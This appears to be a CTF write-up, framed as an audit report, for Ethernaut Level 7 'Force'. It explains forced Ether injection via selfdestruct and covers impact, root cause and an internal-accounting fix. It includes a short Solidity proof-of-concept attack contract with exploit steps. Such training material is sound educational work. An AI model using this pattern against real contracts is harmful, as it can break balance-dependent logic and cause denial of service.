# 🔐 Ethernaut Level 7 — Force | Security Audit Report

**Auditor:** Will_Vandom
**Date:** April 2026
**Severity:** 🟡 Medium (Context Dependent)
**SWC Reference:** SWC-132 — Unexpected Ether Balance

---

## 📌 Target Contract

```solidity
contract Force { /* empty */ }
```

The target contract does not implement any payable functions (`receive()` or `fallback()`), and appears incapable of receiving Ether through standard transaction flows.

---

## 🚨 Vulnerability

### Forced Ether Injection via `selfdestruct`

The `selfdestruct` opcode operates at the EVM level and allows a contract to forcibly transfer its entire Ether balance to any target address.

This mechanism bypasses:

* `receive()` and `fallback()` functions
* Solidity-level access control
* Any logic intended to block Ether transfers

As a result, Ether can be sent to contracts that are not designed to accept it.

---

## 🎯 Impact

An attacker can forcibly send Ether to the target contract, violating assumptions about its balance.

This may lead to:

* ❌ Broken invariants (e.g., assumptions that balance == 0)
* ❌ Incorrect contract logic based on `address(this).balance`
* ❌ Potential denial of service in contracts relying on strict balance conditions

---

## ⚙️ Attack Contract (Proof of Concept)

```solidity
contract attack {

    constructor() payable {}

    receive() external payable {}

    function getbalance() public view returns(uint){
        return address(this).balance;
    }

    function hack(address payable _to) public {
        selfdestruct(_to);
    }
}
```

---

## 🧪 Exploit Steps

1. Deploy the `attack` contract with a non-zero Ether value
2. Verify the contract holds Ether using `getbalance()`
3. Call `hack(target_address)` with the address of the `Force` contract
4. The `selfdestruct` opcode is executed
5. Ether is forcibly transferred to the target contract

✅ Result:
The target contract balance increases despite having no payable functions.

---

## 🧠 Root Cause

The contract assumes it cannot receive Ether unless explicitly designed to do so.

However, this assumption is invalid because:

* Ether transfers via `selfdestruct` bypass all Solidity-level restrictions
* Contracts cannot reject such transfers

---

## ⚠️ Attack Preconditions

* The contract relies on `address(this).balance` for critical logic
* The contract assumes Ether cannot be received without payable functions

---

## 🛠️ Recommendation / Fix

**Note:**
In this specific contract, no fix is required as there is no logic depending on the contract balance.

However, this issue highlights a dangerous design pattern that should be avoided in real-world contracts.

### ❌ Unsafe Pattern

```solidity
require(address(this).balance == 0);
```

### ✅ Recommended Approach (General Best Practice)

Avoid relying on `address(this).balance` for critical logic.
Instead, use internal accounting to track deposits:

```solidity
uint256 private _balance;

function deposit() external payable {
    _balance += msg.value;
}
```

---

## 📚 Additional Notes

* The `selfdestruct` behavior is defined at the EVM level and cannot be prevented by Solidity code
* Developers should design contracts assuming they may receive Ether unexpectedly
* Recent updates (e.g., EIP-6780) modify `selfdestruct` behavior, but forced Ether transfer remains possible in many contexts

---

## ✅ Conclusion

The contract is vulnerable to forced Ether injection due to reliance on incorrect assumptions about Ether reception.

While this issue does not directly impact this specific contract due to the absence of logic, it represents a critical design risk in real-world smart contracts and should be accounted for during development.
